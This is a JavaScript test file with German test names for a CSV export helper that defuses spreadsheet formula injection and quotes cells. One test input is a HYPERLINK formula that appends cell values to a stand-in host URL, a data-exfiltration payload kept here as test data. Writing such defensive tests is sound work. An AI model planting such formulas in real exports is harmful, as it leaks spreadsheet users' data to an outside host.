import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { csvCell, toCsv } from "../src/csv.js";

describe("csvCell – Formeln neutralisieren", () => {
  it("entschärft eine HYPERLINK-Formel", () => {
    const eingabe = '=HYPERLINK("http://x.example/"&A1&B1,"Klicken")';
    const aus = csvCell(eingabe);
    assert.ok(aus.startsWith("\"'="), `beginnt nicht mit Hochkomma: ${aus}`);
    assert.ok(aus.endsWith('"'), "nicht gequotet");
    assert.ok(!aus.startsWith("="), "würde als Formel starten");
  });

  it("entschärft alle Formel-Startzeichen", () => {
    for (const s of ["=1+1", "+1", "@sum(A1)", "\t=1", "\r=1", "-Müller"]) {
      assert.ok(csvCell(s).startsWith("\"'"), `nicht entschärft: ${JSON.stringify(s)}`);
    }
  });

  it("lässt reine Zahlen in Ruhe, auch negative und deutsche Dezimalzahlen", () => {
    assert.equal(csvCell(-5), "-5");
    assert.equal(csvCell("-5"), "-5");
    assert.equal(csvCell("12,3"), "12,3");
    assert.equal(csvCell("-0,5"), "-0,5");
    assert.equal(csvCell(42), "42");
  });

  it("quotet Trennzeichen, Anführungszeichen und Zeilenumbrüche", () => {
    assert.equal(csvCell("Meier;Sohn"), '"Meier;Sohn"');
    assert.equal(csvCell('Sagt "Hallo"'), '"Sagt ""Hallo"""');
    assert.equal(csvCell("Zeile1\nZeile2"), '"Zeile1\nZeile2"');
    assert.equal(csvCell("Zeile1\r\nZeile2"), '"Zeile1\r\nZeile2"');
  });

  it("macht aus null und undefined einen leeren Text", () => {
    assert.equal(csvCell(null), "");
    assert.equal(csvCell(undefined), "");
    assert.equal(csvCell(""), "");
  });

  it("lässt harmlosen Text unverändert", () => {
    assert.equal(csvCell("Familie Öztürk"), "Familie Öztürk");
    assert.equal(csvCell("D-KEWW"), "D-KEWW");
    assert.equal(csvCell("Motorsegler (TMG)"), "Motorsegler (TMG)");
  });

  it("entschärft auch ein Ticket, das wie eine Formel aussieht", () => {
    assert.equal(csvCell("+49"), "\"'+49\"");
  });
});

describe("toCsv", () => {
  it("verbindet Zellen mit Semikolon und Zeilen mit CRLF", () => {
    assert.equal(toCsv([["a", "b"], ["c", "d"]]), "a;b\r\nc;d");
  });

  it("wendet die Entschärfung auf jede Zelle an", () => {
    const aus = toCsv([["ok", "=BÖSE()"]]);
    assert.equal(aus, "ok;\"'=BÖSE()\"");
  });

  it("kommt mit leeren Zeilen und fehlenden Werten zurecht", () => {
    assert.equal(toCsv([[], ["a", null, undefined]]), "\r\na;;");
  });
});
